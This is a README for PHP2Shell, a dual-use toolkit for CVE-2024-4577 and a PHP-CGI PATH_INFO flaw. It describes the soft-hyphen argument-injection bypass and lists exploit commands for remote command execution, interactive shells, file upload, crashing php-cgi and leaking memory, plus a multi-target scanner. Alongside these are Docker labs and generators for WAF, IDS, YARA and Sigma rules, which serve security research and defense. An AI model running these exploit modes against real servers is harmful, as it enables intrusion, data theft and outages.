# PHP2Shell

<p align="center">
  <img src="https://img.shields.io/badge/CVE-2024--4577-red?style=for-the-badge" alt="CVE-2024-4577">
  <img src="https://img.shields.io/badge/CVE-2026--129538-purple?style=for-the-badge" alt="CVE-2026-129538">
  <img src="https://img.shields.io/badge/Python-3.10+-blue?style=for-the-badge&logo=python&logoColor=white" alt="Python 3.10+">
  <img src="https://img.shields.io/badge/Docker-Lab-2496ED?style=for-the-badge&logo=docker&logoColor=white" alt="Docker">
  <img src="https://img.shields.io/badge/License-MIT-green?style=for-the-badge" alt="MIT License">
</p>

Toolkit nghiên cứu lỗ hổng PHP-CGI. Hỗ trợ scan, exploit, detect và tạo defense rules cho nhiều CVE.

---

## Covered CVEs

| CVE | CVSS | Bug Class | Platform |
|-----|------|-----------|----------|
| **CVE-2024-4577** — PHP CGI Argument Injection | 9.8 Critical | Argument Injection (Best-Fit Mapping) | Windows |
| **CVE-2026-129538** — PATH_INFO OOB Read/Write | 6.9 Medium | Memory Corruption (OOB R/W) | Cross-platform |

## Quick Start

```bash
git clone https://github.com/YOUR_USERNAME/php2shell.git
cd php2shell
pip install -e .
```

### CVE-2024-4577

```bash
make lab-up                                                    # start lab
php2shell exploit http://localhost:8080/hello.php --mode check  # vuln check
php2shell exploit http://localhost:8080/hello.php --mode exec -c "id"
php2shell exploit http://localhost:8080/hello.php --mode shell  # interactive
```

### CVE-2026-129538

```bash
make lab-pathinfo-up                                                     # start lab
php2shell pathinfo http://localhost:8082/pathinfo_test.php --mode check   # vuln check
php2shell pathinfo http://localhost:8082/pathinfo_test.php --mode crash   # DoS test
php2shell pathinfo http://localhost:8082/pathinfo_test.php --mode leak    # memory leak
```

## Log Detection Demo

```bash
php2shell analyze-log --demo
php2shell evaluate
```

| Case | TP | FP | FN | TN | Precision | Recall |
|------|---:|---:|---:|---:|----------:|-------:|
| CVE-2024-4577 | 2 | 0 | 0 | 10 | 1.000 | 1.000 |
| CVE-2026-129538 | 2 | 0 | 0 | 10 | 1.000 | 1.000 |
| Config file probe | 2 | 0 | 0 | 10 | 1.000 | 1.000 |

---

## How It Works

### CVE-2024-4577: Best-Fit Mapping Bypass

<p align="center">
  <img src="docs/images/cve-2024-4577-flow.svg" alt="CVE-2024-4577 flow" width="100%">
</p>

- CVE-2012-1823 fix chặn `-` (0x2D) trong CGI query string
- Windows Best-Fit mapping: soft hyphen `0xAD` → `0x2D`
- Gửi `%AD` thay `%2D` → bypass filter → inject CLI flags → RCE

### CVE-2026-129538: PATH_INFO Pointer Underflow

<p align="center">
  <img src="docs/images/cve-2026-129538-flow.svg" alt="CVE-2026-129538 flow" width="100%">
</p>

- `init_request_info()` sửa PATH_INFO bằng cách trừ suffix length
- Khi `suffix_len > PATH_INFO_len` → pointer trỏ trước buffer
- OOB read → leak memory qua `$_SERVER['PATH_INFO']`
- OOB write → null byte tại offset âm → crash php-cgi

## Lab Environment

A/B containers cho từng CVE:

| Container | Port | CVE | PHP | Status |
|-----------|------|-----|-----|--------|
| `vulnerable` | 8080 | CVE-2024-4577 | 8.1.28 | Vuln |
| `patched` | 8081 | CVE-2024-4577 | 8.3.8 | Patched |
| `pathinfo-vuln` | 8082 | CVE-2026-129538 | 8.5.12 | Vuln |
| `pathinfo-patched` | 8083 | CVE-2026-129538 | 8.5.13 | Patched |

```bash
make lab-all-up          # start tất cả
make lab-up              # chỉ CVE-2024-4577
make lab-pathinfo-up     # chỉ CVE-2026-129538
make lab-all-down        # stop tất cả
```

## Exploit Modes

### CVE-2024-4577

| Mode | Mô tả |
|------|--------|
| `check` | Kiểm tra lỗ hổng (không phá) |
| `exec` | Chạy 1 command |
| `shell` | Interactive shell |
| `upload` | Upload file lên target |
| `info` | Thu thập thông tin hệ thống |

### CVE-2026-129538

| Mode | Mô tả |
|------|--------|
| `check` | Probe PATH_INFO rewrite (không phá) |
| `crash` | Trigger OOB write → crash php-cgi |
| `leak` | Trigger OOB read → đọc memory |

## Scanner

```bash
php2shell scan http://target/ --cve 2024-4577      # scan 1 CVE
php2shell scan http://target/ --cve 2026-129538
php2shell scan http://target/ --cve all --confirm   # scan tất cả
php2shell scan -f targets.txt --cve all --format json -o results.json
```

## Defense Rules

```bash
php2shell defend --type all -o ./rules/                        # tất cả rules
php2shell defend --cve 2024-4577 --type modsecurity -o ./waf/  # theo CVE
php2shell defend --cve 2026-129538 --type suricata -o ./ids/
```

Rules có sẵn cho cả 2 CVE:

- **ModSecurity** — `.conf`
- **Snort 3** — `.rules`
- **Suricata** — `.rules`
- **YARA** — `.yar`
- **Sigma** — `.yml`

### Log Analysis

```bash
php2shell analyze-log /var/log/apache2/access.log --case cve-2024-4577
php2shell analyze-log /var/log/apache2/access.log --case cve-2026-129538
php2shell evaluate --format json
```

## Docs

- [CVE-2024-4577 Analysis](docs/TECHNICAL_ANALYSIS.md) — root cause, exploit chain, patch
- [CVE-2026-129538 Analysis](docs/CVE-2026-129538_ANALYSIS.md) — PATH_INFO OOB, trigger, impact
- [Best-Fit Mapping](docs/BEST_FIT_MAPPING.md) — Windows character mapping
- [CVE Timeline](docs/CVE_TIMELINE.md) — từ CVE-2012-1823 đến nay
- [Detection Guide](docs/DETECTION_GUIDE.md) — blue team playbook

## Project Structure

```
php2shell/
├── src/php2shell/
│   ├── core/               # Exploit engines
│   │   ├── encoder.py      # Best-Fit encoding (CVE-2024-4577)
│   │   ├── exploit.py      # CVE-2024-4577 exploit
│   │   ├── pathinfo.py     # CVE-2026-129538 exploit
│   │   ├── payloads.py     # CVE-2024-4577 payloads
│   │   ├── pathinfo_payloads.py
│   │   └── transport.py    # HTTP transport (shared)
│   ├── scanner/            # Vulnerability scanner
│   ├── defense/            # Rule generators, log detection
│   ├── utils/
│   └── cli.py
├── lab/                    # Docker lab (vuln + patched per CVE)
├── defense/                # Static rule files
├── docs/
├── tests/
└── examples/
```

## Dev

```bash
pip install -e ".[dev]"
make test                   # unit tests
make lab-all-up && make test-integration
make lint
make format
```

## References

### CVE-2024-4577
- [DEVCORE Blog](https://devco.re/blog/2024/06/06/security-alert-cve-2024-4577-php-cgi-argument-injection-vulnerability-en/)
- [watchTowr Labs](https://labs.watchtowr.com/no-way-php-strikes-again-cve-2024-4577/)
- [NVD](https://nvd.nist.gov/vuln/detail/CVE-2024-4577)

### CVE-2026-129538
- [GHSA-5j3f-64r7-f564](https://github.com/php/php-src/security/advisories/GHSA-5j3f-64r7-f564)
- [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-129538)
- [PHP Changelog](https://www.php.net/ChangeLog-8.php)

## License

MIT License. Xem [LICENSE](LICENSE).

**Chỉ dùng cho mục đích nghiên cứu bảo mật và học tập.** Xem [DISCLAIMER.md](DISCLAIMER.md).
